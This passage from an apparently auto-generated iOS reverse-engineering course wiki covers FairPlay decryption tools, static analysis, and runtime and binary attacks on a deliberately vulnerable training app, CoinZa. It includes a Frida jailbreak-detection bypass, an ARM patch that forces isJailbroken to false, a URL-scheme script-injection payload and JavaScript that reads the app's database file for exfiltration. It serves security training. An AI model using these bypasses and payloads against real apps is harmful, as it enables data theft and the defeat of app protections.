The decryption technique varies depending on the iOS version of the target device:

| iOS Version | Recommended Tool | Key Characteristics |
|-------------|------------------|---------------------|
| iOS 8-13    | Bagbak           | Supports app extensions, uses Frida, node.js dependent |
| iOS < 11.0  | Clutch           | Dumps decrypted app to `/private/var/mobile/Documents/Dumped` |
| iOS 11.x    | bfinject         | Requires app to be running in foreground, uses LiberiOS or Electra jailbreak |
| iOS 12.x    | frida-ios-dump   | Python-based, integrates with Frida |

The decryption process involves:
1. Obtaining a jailbroken device
2. Installing the target application from the App Store
3. Using the appropriate decryption tool to extract the decrypted binary
4. Transferring the decrypted IPA to the analysis machine

Sources: [Module-2/README.md:9-112]()

## Static Analysis Phase

Static analysis examines the application without execution, focusing on its files, code, and structure.

### Application Structure Analysis

```mermaid
graph TD
    IPA["Decrypted IPA File"] --> Extraction["Extract IPA Contents"]
    Extraction --> AppBundle["Application Bundle (.app)"]
    
    AppBundle --> Binary["Main Application Binary"]
    AppBundle --> InfoPlist["Info.plist"]
    AppBundle --> Frameworks["Frameworks/ Directory"]
    AppBundle --> Resources["Resources/ Directory"]
    
    Binary --> Disassembly["Disassemble Binary"]
    Binary --> ClassDump["Dump Classes"]
    
    InfoPlist --> URLSchemes["URL Schemes"]
    InfoPlist --> Permissions["App Permissions"]
    InfoPlist --> ATSSettings["ATS Settings"]
    InfoPlist --> CustomKeys["Custom Keys"]
    
    Frameworks --> FrameworkVersions["Framework Versions"]
    Frameworks --> VulnerableFrameworks["Potentially Vulnerable Frameworks"]
    
    Resources --> ConfigFiles["Configuration Files"]
    Resources --> DatabaseFiles["Database Files"]
    Resources --> Certificates["Certificates"]
    Resources --> UIFiles["UI Files (Storyboards, XIBs)"]
```

Sources: [Module-3/README.md:9-22]()

### Configuration and Embedded Files Analysis

Key files to examine include:
- `Info.plist`: Contains application configuration, URL schemes, permission usage, and transport security settings
- JSON configuration files: May contain API endpoints, credentials, or hardcoded settings
- CoreData models: Can be decompiled with `momdec` to understand data structures
- SQLite databases: May contain sensitive information or insight into application functionality

Example targets to look for:
- Hardcoded credentials or API keys
- Insecure transport security settings (`NSAppTransportSecurity`)
- Custom URL schemes (`CFBundleURLTypes`)
- Debug or test functionality flags

Sources: [Module-3/README.md:23-27]()

### Third-Party Framework Analysis

Analyzing the frameworks bundled with the application is crucial for identifying potential vulnerabilities. These frameworks are located in the `Frameworks/` directory.

Critical aspects to check:
- Framework versions (found in their respective `Info.plist` files)
- Known vulnerabilities in specific versions
- Insecure implementations or configurations
- In the example application, AFNetworking 2.5.1 was identified as vulnerable to SSL validation issues

Sources: [Module-3/README.md:29-34](), [Module-4/README.md:149-150]()

### Class Dumping Techniques

Class dumping extracts the Objective-C class interfaces, providing insights into the application's structure and functionality:

1. The primary tool for this is `class-dump-z`, which extracts class interfaces, methods, and property definitions:
   ```
   class-dump-z AppBinary > dump.txt
   ```

2. Analyzing the dumped classes reveals:
   - Application features through descriptive method names
   - Security-related methods (encryption, authentication)
   - Potential entry points for exploitation
   - Internal APIs and data structures

Sources: [Module-3/README.md:35-43]()

### Binary Disassembly and Decompilation

Two main tools are used for disassembling and decompiling iOS binaries:

| Tool | Type | Strengths |
|------|------|-----------|
| Hopper | Commercial (trial available) | Good decompilation to pseudo-code, interactive interface, supports binary patching |
| Ghidra | Free, open-source | Comprehensive analysis features, supports multiple architectures, extensible |

Key analysis targets:
- Security-critical functions (authentication, encryption)
- Client-side validation logic
- Jailbreak detection mechanisms
- Interesting strings like "secret", "private", "test", or "debug"
- Feature flags and licensing checks

Examples of valuable findings include client-side checks like the `isProVersion` flag that controls premium features, which was discovered in the sample application.

Sources: [Module-3/README.md:45-136]()

## Dynamic Analysis Phase

Dynamic analysis involves examining the application during runtime to understand its behavior and identify security vulnerabilities.

### iOS Reverse Engineering Tools Ecosystem

```mermaid
graph TB
    subgraph "Dynamic Analysis Tools"
        Cycript["Cycript\nRuntime Manipulation"]
        Frida["Frida\nInstrumentation Framework"]
        BetterCap["BetterCap\nNetwork Analysis"]
        iTunnel["iTunnel\nSSH over USB"]
    end
    
    subgraph "Target Areas"
        URLScheme["URL Scheme Handling"]
        WebView["WebView Implementation"]
        NetworkSecurity["TLS/SSL Validation"]
        JailbreakDetection["Jailbreak Detection"]
        ClientValidation["Client-side Validation"]
        DataStorage["Local Data Storage"]
    end
    
    Cycript --> JailbreakDetection
    Cycript --> ClientValidation
    
    Frida --> JailbreakDetection
    Frida --> ClientValidation
    Frida --> DataStorage
    
    BetterCap --> NetworkSecurity
    
    iTunnel --> Cycript
    iTunnel --> Frida
```

Sources: [Module-4/README.md:228-476]()

### URL Scheme Testing

URL scheme testing exploits custom URL handlers implemented by the application:

1. Identify custom URL schemes in `Info.plist` (under `CFBundleURLTypes`)
2. Analyze URL handling logic in the application binary
3. Craft malicious URLs to test:
   - Parameter injection
   - Path traversal
   - Cross-site scripting via WebView rendering
   - Open redirects

In the example application, a vulnerability was found where the application accepted arbitrary HTML in a URL parameter and rendered it in a WebView without sanitization:
```
coinza://news/<html-content>
```

Sources: [Module-4/README.md:33-70]()

### WebView and JavaScript Injection

WebView implementations often introduce security vulnerabilities:

1. Identify WebViews that render remote or user-controlled content
2. Test for JavaScript execution capabilities
3. Check for file access permissions (`allowFileAccessFromFileURLs`)
4. Exploit JavaScript bridges that expose native functionality

In the example application, a WebView vulnerability allowed accessing local files and sending them to a remote server:

```javascript
// Example of malicious JavaScript that could extract database files
var xmlhttp = new XMLHttpRequest();
documentsPath = document.URL.split('/').slice(0, -1).join('/');
filePath = documentsPath + '/' + 'sqlcipher.db';
xmlhttp.open('GET', filePath, true);
xmlhttp.send();
```

Sources: [Module-4/README.md:71-146]()

### Network Traffic Analysis

Network traffic analysis identifies insecure data transmission:

1. Configure a proxy like BetterCap to intercept network traffic
2. Set up a Man-in-the-Middle attack to intercept TLS/SSL traffic
3. Analyze request/response patterns and data formats
4. Identify insecure implementations of certificate validation

The sample application used AFNetworking 2.5.1, which had a vulnerability that accepted invalid SSL certificates, allowing MitM attacks.

Sources: [Module-4/README.md:149-225]()

### Runtime Manipulation

Runtime manipulation tools allow modifying application behavior during execution:

| Tool | Capabilities | Use Cases |
|------|--------------|-----------|
| Cycript | Interactive Objective-C bridge | Modifying UI elements, bypassing jailbreak detection, inspecting objects |
| Frida | Dynamic instrumentation framework | Function hooking, method swizzling, property modification |

Common techniques include:
- Bypassing jailbreak detection by overriding detection methods
- Modifying property values to enable premium features
- Intercepting security-critical function calls
- Accessing restricted application functionality

Example of Frida script to bypass jailbreak detection:
```javascript
function bypassJailbreakDetection() {
    try {
        var hook = ObjC.classes.Utils['+ isJailbroken'];
        Interceptor.attach(hook.implementation, {
            onLeave: function(oldValue) {
                _newValue = ptr("0x0");
                oldValue.replace(_newValue);
            }
        });
    } catch(err) {
        console.log("[-] Error: " + err.message);
    }
}
```

Sources: [Module-4/README.md:227-476]()

## Binary Patching Phase

Binary patching is the process of modifying the application's machine code to permanently alter its behavior.

### Binary Patching Workflow

```mermaid
flowchart LR
    A["Identify Target Function"] --> B["Analyze Assembly Code"]
    B --> C["Identify Critical Instructions"]
    C --> D["Replace Instructions"]
    D --> E["Generate New Binary"]
    E --> F["Repackage Application"]
    F --> G["Install on Device"]
```

Sources: [Module-5/README.md:1-50]()

### Identifying Target Functions

Functions to target for binary patching include:
- Jailbreak detection methods
- License validation
- Feature flags
- Authentication bypass

These are typically identified during the static and dynamic analysis phases.

### Modifying Assembly Instructions

The process involves:
1. Loading the binary in a disassembler like Hopper
2. Locating the target function
3. Identifying critical instructions that control the behavior
4. Replacing those instructions with modified ones

Example: Bypassing jailbreak detection in the sample application:
1. The `isJailbroken` method was identified as the jailbreak detection function
2. The return value was determined by an `orr` instruction:
   ```assembly
   orr w20, wzr, #0x1
   ```
3. This was replaced with:
   ```assembly
   movz w20, #0x0
   ```
4. This modification forced the function to always return `false`, disabling jailbreak detection

Sources: [Module-5/README.md:15-39]()

### Generating and Deploying the Patched Binary

After modifying the binary:
1. Generate a new executable (in Hopper: File > Produce New Executable)
2. Replace the original binary in the application bundle
3. Repackage the application into an IPA:
   ```bash
   zip -qry Modified.ipa Payload
   ```
4. Install the modified application using a tool like Cydia Impactor
5. Test the modified application to verify the changes

Sources: [Module-5/README.md:40-50]()

## Advantages and Limitations of Each Approach

| Phase | Advantages | Limitations |
|-------|------------|-------------|
| Static Analysis | No device needed, comprehensive view of code and resources | Cannot observe runtime behavior, decompilation not always accurate |
| Dynamic Analysis | Real-time behavior observation, interactive testing | Requires device setup, changes not permanent, initialization code executes before hooks |
| Binary Patching | Permanent modifications, no need for runtime hooks | Requires ARM assembly knowledge, more complex, difficult to update with app changes |

## Conclusion

The iOS reverse engineering process provides a systematic approach to understanding and modifying iOS applications. Starting with decryption, progressing through static and dynamic analysis, and culminating in binary patching, this workflow enables security researchers to thoroughly examine iOS applications for vulnerabilities and insecure implementations.

Key insights from the process include:
- Each phase offers unique insights into the application's security posture
- The combined approach provides a comprehensive security assessment
- Findings from one phase often inform the testing in subsequent phases
- The most critical vulnerabilities often result from client-side validation, insecure data storage, or outdated dependencies

For security researchers and developers, understanding this process highlights the importance of implementing proper security controls in iOS applications and the need for regular security testing.

Sources: [Module-3/README.md:140-143](), [Module-4/README.md:483-486](), [Module-5/README.md:51-54]()

---

# Page: Decrypting iOS Applications

# Decrypting iOS Applications

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [Module-2/README.md](Module-2/README.md)

</details>



## Purpose and Scope

This document covers the process of decrypting iOS applications, which is a critical first step in reverse engineering iOS apps. Due to Apple's FairPlay Digital Rights Management (DRM) technology, all applications downloaded from the App Store are encrypted. Decryption is necessary to access the application binary for further static and dynamic analysis. For information on analyzing the decrypted application, see [Static Analysis](#3.2) and [Dynamic Analysis and Exploitation](#3.3).

## iOS App Encryption Overview

iOS applications are protected by FairPlay DRM encryption. To analyze the code and resources within an application, security researchers must first obtain a decrypted version of the app.

```mermaid
flowchart TD
    A["App Store"] -->|"Download (Encrypted)"| B["Encrypted IPA"]
    B -->|"Decryption Process"| C["Decrypted IPA"]
    C -->|"Static Analysis"| D["Class Analysis, Resources Examination"]
    C -->|"Dynamic Analysis"| E["Runtime Manipulation, Exploitation"]
    
    subgraph "Decryption Mechanism"
        F["iOS loads encrypted app into memory"]
        G["Decryption tool dumps decrypted code from memory"]
        H["Tool saves decrypted binary to disk"]
        F --> G --> H
    end
```

**Diagram: iOS Application Decryption Process Flow**

Sources: [Module-2/README.md:3-5]()

## Decryption Tools by iOS Version

The selection of the appropriate decryption tool depends primarily on the iOS version running on the jailbroken device. Each tool has specific compatibility ranges and installation requirements.

```mermaid
graph TD
    A["iOS Version?"] -->|"iOS 8-13"| B["Bagbak"]
    A -->|"iOS < 11.0"| C["Clutch"]
    A -->|"iOS 11.x"| D["bfinject"]
    A -->|"iOS 12.x"| E["frida-ios-dump"]
    
    B -->|"Outputs"| F["Decrypted IPA"]
    C -->|"Outputs"| F
    D -->|"Outputs"| F
    E -->|"Outputs"| F
    
    F -->|"Contains"| G["Decrypted Binary"]
    F -->|"Contains"| H["Application Resources"]
```

**Diagram: iOS Decryption Tools by Version Compatibility**

Sources: [Module-2/README.md:9-34](), [Module-2/README.md:35-58](), [Module-2/README.md:60-88](), [Module-2/README.md:90-111]()

## Decryption Methods

### Bagbak Method (iOS 8-13)

Bagbak is a versatile tool that works with iOS 8-13, including checkra1n jailbreaks on newer firmware. It's notable for supporting the decryption of App Extensions, which many other tools cannot handle.

**Prerequisites:**
- Jailbroken iOS device
- Node.js installed on desktop
- Frida installed on the iOS device
- USB connection to the device

**Steps:**
1. Install Frida on the jailbroken device
2. Install Bagbak on the desktop: `npm install -g bagbak`
3. Connect the device via USB
4. Run the decryption command: `bagbak [AppName or bundle identifier]`
5. Check the `dump` folder for the decrypted binaries and packed IPA

**Advanced Tips:**
- Use `bagbak -l` to list available apps
- For multiple connected devices, use `--uuid` to specify the target device
- If an app crashes during decryption, manually launch it first to improve stability

Sources: [Module-2/README.md:9-34]()

### Clutch Method (iOS < 11.0)

Clutch is the primary tool for decrypting applications on iOS versions earlier than 11.0.

**Prerequisites:**
- Jailbroken iOS device running iOS < 11.0
- iTunnel or similar for USB SSH forwarding
- SSH access to the device

**Steps:**
1. Download the application from the App Store
2. Forward SSH traffic via USB using iTunnel: `itnl --lport 2222 --iport 22`
3. SSH into the device: `ssh -p 2222 root@localhost`
4. List installed applications with Clutch: `Clutch -i`
5. Decrypt the target application: `Clutch -d [index]`
6. Copy the decrypted IPA to your computer: `scp -P 2222 root@localhost:/private/var/mobile/Documents/Dumped/[app-name].ipa ~/Desktop/`

Sources: [Module-2/README.md:35-58](), [Module-2/README.md:156-163]()

### bfinject Method (iOS 11.x)

bfinject is designed specifically for iOS 11.x devices and requires the application to be running in the foreground during decryption.

**Prerequisites:**
- Jailbroken iOS device running iOS 11.x
- iTunnel or similar for USB SSH forwarding
- SSH access to the device

**Steps:**
1. Download the application from the App Store
2. Forward SSH traffic via USB using iTunnel: `itnl --lport 2222 --iport 22`
3. SSH into the device: `ssh -p 2222 root@localhost`
4. For LiberiOS jailbreak, enable binpack: `export PATH=$PATH:/jb/usr/bin:/jb/bin:/jb/sbin:/jb/usr/sbin:/jb/usr/local/bin:/sbin:/usr/sbin:/usr/local/bin:`
5. Navigate to the bfinject directory: `cd /jb/bfinject`
6. Launch the application on your device (must be running in foreground)
7. Decrypt the application: `bash bfinject -P [app-name] -L decrypt`
8. Copy the decrypted IPA to your computer: `scp -P 2222 root@localhost:/private/var/mobile/Containers/Bundle/Application/{app-uuid}/Documents/decrypted-app.ipa ~/Desktop/`

**Finding the Correct App Name:**
The `[app-name]` parameter required by bfinject is the name of the application folder, which may differ from the name shown on the Springboard. To find the correct name:
1. Navigate to the applications directory: `cd /private/var/containers/Bundle/Application`
2. List and sort folders by modification date: `ls -lat`
3. Locate your recently downloaded application (should be at the top)
4. Use the folder name inside the UUID directory as the `[app-name]` parameter

Sources: [Module-2/README.md:60-88](), [Module-2/README.md:117-130](), [Module-2/README.md:131-154]()

### frida-ios-dump Method (iOS 12.x)

frida-ios-dump is a Python-based tool that uses Frida to decrypt applications on iOS 12.x devices.

**Prerequisites:**
- Jailbroken iOS device running iOS 12.x
- iTunnel or similar for USB SSH forwarding
- frida-ios-dump downloaded on your computer
- Frida installed on the iOS device

**Steps:**
1. Download the application from the App Store
2. Forward SSH traffic via USB using iTunnel: `itnl --lport 2222 --iport 22`
3. Navigate to the frida-ios-dump directory on your computer
4. Edit `dump.py` to match your device's settings (SSH port, root password)
5. List installed applications: `./dump.py -l`
6. Decrypt the application using its bundle identifier: `./dump.py [identifier]`
7. The decrypted IPA will be saved in the current directory

Sources: [Module-2/README.md:90-111]()

## Decryption Technical Details

The decryption tools mentioned above all operate on the same fundamental principle: iOS must decrypt applications in memory before execution, and these tools exploit this fact to extract the decrypted code.

```mermaid
sequenceDiagram
    participant AS as "App Store"
    participant iOS as "iOS System"
    participant Mem as "Device Memory"
    participant DT as "Decryption Tool"
    participant FS as "File System"
    
    AS->>iOS: Encrypted Application
    iOS->>FS: Store encrypted IPA
    FS->>iOS: Load encrypted application
    iOS->>Mem: Decrypt application for execution
    DT->>Mem: Dump decrypted code segments
    DT->>FS: Save decrypted binary to disk
    FS->>DT: Return path to decrypted IPA
```

**Diagram: Technical Flow of iOS App Decryption**

Sources: [Module-2/README.md:3-5]()

## Common Issues and Troubleshooting

### File Transfer Issues
When using SCP to transfer files with spaces in their names, use three backslashes for each space:
```
scp -P 2222 root@localhost:/private/var/mobile/Documents/Dumped/app\\\ with\\\ space.ipa ~/Desktop/
```

### bfinject Compatibility
bfinject may throw a "Unknown jailbreak. Aborting." error if your jailbreak doesn't match its expected file structure. This occurs because bfinject specifically checks for Electra or LiberiOS jailbreak indicators. The solution is to modify the `bfinject` script to recognize your jailbreak environment by adding conditions to the detection logic.

### Alternative File Transfer Methods
If SCP is not working on iOS < 11.0, you can use tools like iExplorer or iFunBox with Apple File Conduit 2 (AFC2) to transfer the decrypted IPA by navigating to `/private/var/mobile/Documents/Dumped/` and using drag-and-drop.

Sources: [Module-2/README.md:156-163](), [Module-2/README.md:131-154]()

## Automation Tools

For those who find the manual process cumbersome, there are automation scripts available that streamline the decryption workflow. The `decrypt-ios-apps-script` is a Python-based tool that automates the entire process from starting iTunnel to copying the decrypted application to your computer.

Sources: [Module-2/README.md:167-169]()

## Conclusion

Decrypting iOS applications is a foundational step in the reverse engineering process. While relatively straightforward with the appropriate tools, it requires a jailbroken device and the selection of the correct decryption method based on iOS version. Once an application is decrypted, you can proceed to more advanced analysis techniques covered in subsequent modules.

The decryption landscape may change as Apple updates iOS and security mechanisms, but the fundamental approach of extracting decrypted code from memory remains consistent across different tools and techniques.

Sources: [Module-2/README.md:171-173]()

---

# Page: Static Analysis

# Static Analysis

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [Module-3/README.md](Module-3/README.md)

</details>



## Purpose and Scope

Static analysis is the process of examining iOS application code and resources without executing the application. This document details techniques for analyzing an iOS application's structure, embedded files, frameworks, and binary code to identify security vulnerabilities, understand application behavior, and inform further testing.

This page covers:
- Extracting and examining application files from an IPA
- Analyzing configuration files and embedded resources
- Reviewing third-party frameworks and their versions
- Dumping application classes using class-dump-z
- Disassembling and decompiling the application binary using Hopper and Ghidra

For information on analyzing and exploiting running applications, see [Dynamic Analysis and Exploitation](#3.3).

Sources: [Module-3/README.md:3-5]()

## iOS Application Structure Overview

Before diving into analysis techniques, it's important to understand the structure of an iOS application bundle:

```mermaid
graph TD
    A["IPA File (ZIP Archive)"] --> B["Payload Directory"]
    B --> C["AppName.app Bundle"]
    C --> D["Binary Executable"]
    C --> E["Info.plist"]
    C --> F["Frameworks Directory"]
    F --> G["Third-party Frameworks"]
    C --> H["Resources"]
    H --> I["Images & Media"]
    H --> J["Storyboards & XIBs"]
    H --> K["Configuration Files (.plist, .json)"]
    H --> L["CoreData Models (.mom, .momd)"]
    C --> M["embedded.mobileprovision"]
```

Sources: [Module-3/README.md:5-5](), [Module-3/README.md:14-21]()

## Static Analysis Process

The comprehensive static analysis workflow follows these key steps:

```mermaid
flowchart LR
    A["Extract IPA Contents"] --> B["Examine Configuration Files"]
    A --> C["Analyze Third-party Frameworks"]
    A --> D["Dump Application Classes"]
    A --> E["Disassemble/Decompile Binary"]
    
    B --> B1["Info.plist Analysis"]
    B --> B2[".plist/.json File Review"]
    B --> B3["CoreData Model Decompilation"]
    
    C --> C1["Framework Version Identification"]
    C --> C2["Vulnerability Research"]
    
    D --> D1["class-dump-z Analysis"]
    
    E --> E1["Hopper/Ghidra Analysis"]
    E --> E2["String Reference Tracing"]
    E --> E3["Method Implementation Review"]
```

Sources: [Module-3/README.md:3-3](), [Module-3/README.md:9-21](), [Module-3/README.md:23-27](), [Module-3/README.md:29-33](), [Module-3/README.md:35-43](), [Module-3/README.md:45-97]()

## Extracting Application Files

The first step in static analysis is extracting the contents of the iOS application package (IPA):

1. Rename the `.ipa` file to `.zip`
2. Unzip the file to extract the `Payload` directory
3. Access the `.app` bundle inside the `Payload` directory
4. Copy the contents to a working directory for easier access

Example extraction commands:
```bash
mv CoinZa.ipa CoinZa.zip
unzip CoinZa.zip
mkdir CoinZaFiles
mv Payload/CoinZa.app/* CoinZaFiles/
```

Sources: [Module-3/README.md:9-21]()

## Analyzing Embedded Files

iOS applications often contain configuration files that reveal important information about the application's behavior, potential vulnerabilities, and security settings.

### Key Files to Analyze

| File Type | Purpose | What to Look For |
|-----------|---------|-----------------|
| Info.plist | Main app configuration | NSAppTransportSecurity settings, CFBundleURLTypes (URL schemes) |
| .plist files | Configuration data | Hardcoded credentials, API keys, server URLs |
| .json files | Configuration data | API endpoints, feature flags, authentication settings |
| CoreData models | Database structure | Sensitive data storage patterns |

### Info.plist Analysis

The `Info.plist` file contains crucial configuration data, including:

- `NSAppTransportSecurity`: Check for disabled TLS settings that may enable insecure connections
- `CFBundleURLTypes`: Custom URL schemes that could be attack vectors if improperly handled

### CoreData Model Analysis

CoreData models (`.mom`, `.momd`) can be decompiled using the `momdec` tool into `.xcdatamodel` files, which can then be inspected in Xcode to understand the application's data structure.

Sources: [Module-3/README.md:23-27]()

## Analyzing Third-Party Frameworks

Third-party frameworks increase the attack surface of an application and are often outdated, potentially introducing known vulnerabilities.

### Framework Analysis Process

```mermaid
flowchart TD
    A["Locate Frameworks Directory"] --> B["Identify Framework Names"]
    B --> C["Check Framework Versions in Info.plist"]
    C --> D["Research Known Vulnerabilities"]
    
    subgraph "Common Framework Vulnerabilities"
        V1["Outdated SSL/TLS Implementations"]
        V2["Known CVEs in Specific Versions"]
        V3["Insecure Default Configurations"]
        V4["Deprecated API Usage"]
    end
    
    D --- V1
    D --- V2
    D --- V3
    D --- V4
```

Sources: [Module-3/README.md:29-33]()

## Dumping Application Classes

Extracting class and method information provides insight into application architecture, features, and potential vulnerabilities.

### Using class-dump-z

The `class-dump-z` tool generates a text file containing class declarations, method signatures, and instance variable names:

```bash
cd ~/Downloads/CoinZaFiles
class-dump-z CoinZa > dump.txt
```

### What to Look For in Class Dumps

1. Classes with security-related names (Authentication, Encryption, KeyPair)
2. Methods that handle sensitive operations (login, validate, encrypt)
3. Features that might be controlled by flags or settings
4. Debug or test methods that may have been left in production code

Sources: [Module-3/README.md:35-43]()

## Disassembling and Decompiling the Binary

The most comprehensive analysis involves examining the application code at the assembly or decompiled level.

### Tool Comparison

| Feature | Hopper | Ghidra |
|---------|--------|--------|
| Platform | macOS | Windows, Linux, macOS |
| Cost | Commercial (Trial available) | Free (Open Source) |
| ARM Support | Yes (ARMv7, ARM64) | Yes (multiple architectures) |
| Decompilation | Pseudo-code view | Decompiler view |
| Learning Curve | Medium | Steep |
| Notes | Self-closes every 30min in trial version | Requires Java JDK |

### Binary Analysis with Hopper

```mermaid
flowchart TD
    A["Load Binary in Hopper"] --> B["Select Architecture (ARMv7/ARM64)"]
    B --> C["View Disassembled Code"]
    
    C --> D["Procedures Tab (Methods)"]
    C --> E["Str Tab (String References)"]
    
    D --> F["Examine Method Implementation"]
    E --> G["Trace String References"]
    
    F --> H["Switch to Pseudo-code Mode"]
    G --> I["Find References to Strings"]
    I --> J["Locate Methods Using Strings"]
    
    subgraph "Analysis Targets"
        T1["Encryption Implementations"]
        T2["Authentication Methods"]
        T3["Client-side Validation"]
        T4["Debug/Test Code"]
    end
```

#### String Reference Analysis Process
1. Search for sensitive terms (e.g., "secret", "private", "test", "debug", "isProVersion")
2. Locate references to these strings in the code
3. Follow the references to the methods that use them
4. Analyze the methods in pseudo-code mode to understand implementation

### Binary Analysis with Ghidra

1. Create a new project
2. Import the binary (select appropriate architecture)
3. Run analysis with default analyzers
4. Navigate through the Symbol Tree to locate classes and methods
5. Use the Decompiler window to view C-like code representations

Sources: [Module-3/README.md:45-97](), [Module-3/README.md:99-137]()

## Case Study: Finding Vulnerabilities in Client-Side Validation

The following example demonstrates how static analysis can uncover a vulnerability related to "Pro" feature validation:

```mermaid
graph TD
    A["WalletDetailViewController"] --> B["didUpdateWalletBalance: Method"]
    B --> C["Check NSUserDefaults for isProVersion"]
    C -->|"true"| D["Add 20% bonus to transaction"]
    C -->|"false"| E["Standard transaction processing"]
    
    subgraph "Vulnerability"
        F["Client-side validation can be manipulated"]
        F --- C
    end
```

Key code inspection points revealed through static analysis:
1. The application reads a boolean flag `isProVersion` from `NSUserDefaults`
2. When this flag is true, users receive a 20% bonus on transactions
3. Since this check occurs on the client side, it can potentially be manipulated

This example demonstrates how static analysis helps identify security issues without executing the application.

Sources: [Module-3/README.md:70-95]()

## Conclusion

Static analysis is a crucial step in iOS application security testing that provides:

1. Understanding of application structure and embedded resources
2. Identification of outdated or vulnerable dependencies
3. Insight into application features and security controls
4. Discovery of hardcoded credentials or sensitive configuration data
5. Foundation for targeted dynamic analysis

The findings from static analysis directly inform the dynamic analysis and exploitation phase, where discovered vulnerabilities can be verified and exploited in a running environment.

Sources: [Module-3/README.md:139-143]()

---

# Page: Dynamic Analysis and Exploitation

# Dynamic Analysis and Exploitation

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [Module-4/README.md](Module-4/README.md)

</details>



## Purpose and Scope

This document covers techniques for analyzing and exploiting iOS applications during runtime. While static analysis (covered in [Static Analysis](#3.2)) examines an application's code without execution, dynamic analysis involves interacting with a running application to identify and exploit vulnerabilities. This page will explore methodologies for manipulating application behavior, injecting code, and exploiting common vulnerabilities found in iOS applications.

Dynamic analysis typically requires a physical iOS device, as App Store applications are compiled for ARM architecture, not the x86/x86_64 used by iOS simulators. While some techniques require a jailbroken device, others can be performed on standard iOS devices.

Sources: [Module-4/README.md:1-10]()

## Prerequisites and Setup

Before performing dynamic analysis, you'll need:

1. A physical iOS device (jailbroken for some techniques)
2. A test application (in this document, we reference the CoinZa application)
3. Development tools installed (Cydia Impactor, Frida, Cycript, Bettercap)
4. An Apple Developer Account (free or paid)

For installing test applications on your device:
- Sign up for an Apple Developer Account
- Connect your device to your computer
- Use Cydia Impactor to install the application
- Trust the developer certificate on your device

Sources: [Module-4/README.md:12-31]()

## Dynamic Analysis Process Overview

The dynamic analysis process involves several stages, from initial application execution to exploitation of vulnerabilities.

```mermaid
flowchart TD
    A["iOS Application"] --> B["Execution Environment"]
    
    subgraph "Analysis Techniques"
        B --> C1["URL Scheme Analysis"]
        B --> C2["WebView Analysis"]
        B --> C3["Network Traffic Analysis"]
        B --> C4["Runtime Manipulation"]
    end
    
    subgraph "Exploitation Methods"
        C1 --> D1["URL Scheme Injection"]
        C2 --> D2["XSS Attacks"]
        C3 --> D3["Man-in-the-Middle Attacks"]
        C4 --> D4["Jailbreak Detection Bypass"]
        C4 --> D5["Feature Unlocking"]
    end
    
    subgraph "Tools"
        E1["Cycript"]
        E2["Frida"]
        E3["Bettercap"]
        
        E1 --> D4
        E1 --> D5
        E2 --> D4
        E2 --> D5
        E3 --> D3
    end
```

Sources: [Module-4/README.md:1-10](), [Module-4/README.md:32-69](), [Module-4/README.md:149-225](), [Module-4/README.md:227-343](), [Module-4/README.md:344-480]()

## Common Vulnerabilities and Exploitation Techniques

### URL Scheme Injection

URL schemes allow applications to handle custom URLs. When implemented insecurely, they can be exploited to inject malicious content.

#### Vulnerability Analysis

In the CoinZa application, the URL scheme handler for "coinza://" accepts arbitrary content after "news/" and renders it directly in a WebView without proper validation:

```mermaid
sequenceDiagram
    participant User
    participant Safari as "Mobile Safari"
    participant Application as "CoinZa Application"
    participant WebView as "WebViewController"
    
    User->>Safari: Enter malicious URL with HTML content
    Safari->>Application: Open URL "coinza://news/[malicious_html]"
    Application->>Application: Parse URL
    Application->>Application: Remove "news/" from URL
    Application->>WebView: Initialize with HTML content
    Application->>WebView: Present to user
    WebView->>User: Display malicious content
```

The vulnerability exists in the `application:openURL:options:` method of the AppDelegate, which:
1. Checks if the URL contains "news"
2. Removes "news/" from the URL
3. Passes the remaining content directly to a WebViewController
4. Presents the WebViewController to the user

#### Exploitation

To exploit this vulnerability:
1. Create a malicious HTML payload (e.g., redirect to another site)
2. URL-encode the payload
3. Prefix with "coinza://news/"
4. Open the URL in Mobile Safari

Example payload to redirect to Google:
```
coinza://news/%3Chtml%3E%3Cbody%3E%3Cscript%3Edocument.location%20%3D%20%27https%3A%2F%2Fgoogle.com%27%3B%3C%2Fscript%3E%3C%2Fbody%3E%3C%2Fhtml%3E
```

This vulnerability allows attackers to inject arbitrary HTML and JavaScript into the application, potentially leading to phishing attacks.

Sources: [Module-4/README.md:33-69]()

### Cross-Site Scripting (XSS) and Local File Access

Building on the URL scheme injection vulnerability, XSS attacks can be leveraged to access local files within the application's sandbox.

#### Vulnerability Analysis

The WebView in CoinZa accepts and executes arbitrary JavaScript, which can use XMLHttpRequest to access files in the application's directories. Combined with the known location of sensitive files (from static analysis), this allows extraction of confidential data.

Static analysis reveals the application uses SQLCipher with a hardcoded key stored in Info.plist, and creates a database called "sqlcipher.db" in the Documents directory.

#### Exploitation

To exploit this vulnerability:
1. Create a JavaScript payload that:
   - Determines the document URL's base path
   - Uses XMLHttpRequest to read the sqlcipher.db file
   - Sends the file content to an attacker-controlled server
2. URL-encode the payload
3. Prefix with "coinza://news/"
4. Open the URL in Mobile Safari

This attack allows extracting sensitive data from the application's sandbox, including the encrypted SQLite database, which can be decrypted using the hardcoded key found during static analysis.

```mermaid
flowchart TD
    A["URL Scheme Injection: coinza://news/[payload]"] --> B["WebView Loads JavaScript"]
    B --> C["JavaScript Executes in Application Context"]
    C --> D["XMLHttpRequest Access to Local Files"]
    D --> E["sqlcipher.db Retrieved"]
    E --> F["Data Exfiltration"]
    
    subgraph "Application Sandbox"
        G["Documents Directory"]
        H["sqlcipher.db"]
        I["SQLCIPHER_KEY in Info.plist"]
        
        G --> H
    end
    
    D -.-> H
    F -.-> I
```

Sources: [Module-4/README.md:71-147]()

### Man-in-the-Middle (MitM) Attacks

Applications using vulnerable network libraries like AFNetworking 2.5.1 can be susceptible to MitM attacks due to improper SSL certificate validation.

#### Vulnerability Analysis

The CoinZa application uses AFNetworking 2.5.1, which has a known vulnerability where SSL certificate validation is improperly implemented. This allows attackers to intercept HTTPS traffic by presenting fake certificates that would normally be rejected.

The application downloads a whitepaper HTML file from a GitHub repository on every launch, providing an attack surface.

#### Exploitation

To exploit this vulnerability:
1. Set up a MitM proxy (like Bettercap)
2. Target the device's IP address
3. Launch the CoinZa application
4. Intercept HTTPS requests and serve malicious content

```mermaid
sequenceDiagram
    participant App as "CoinZa App"
    participant Attacker as "Bettercap (Attacker)"
    participant GitHub as "GitHub Repository"
    
    App->>Attacker: HTTPS Request for coinza.html
    Attacker->>App: Present Spoofed Certificate
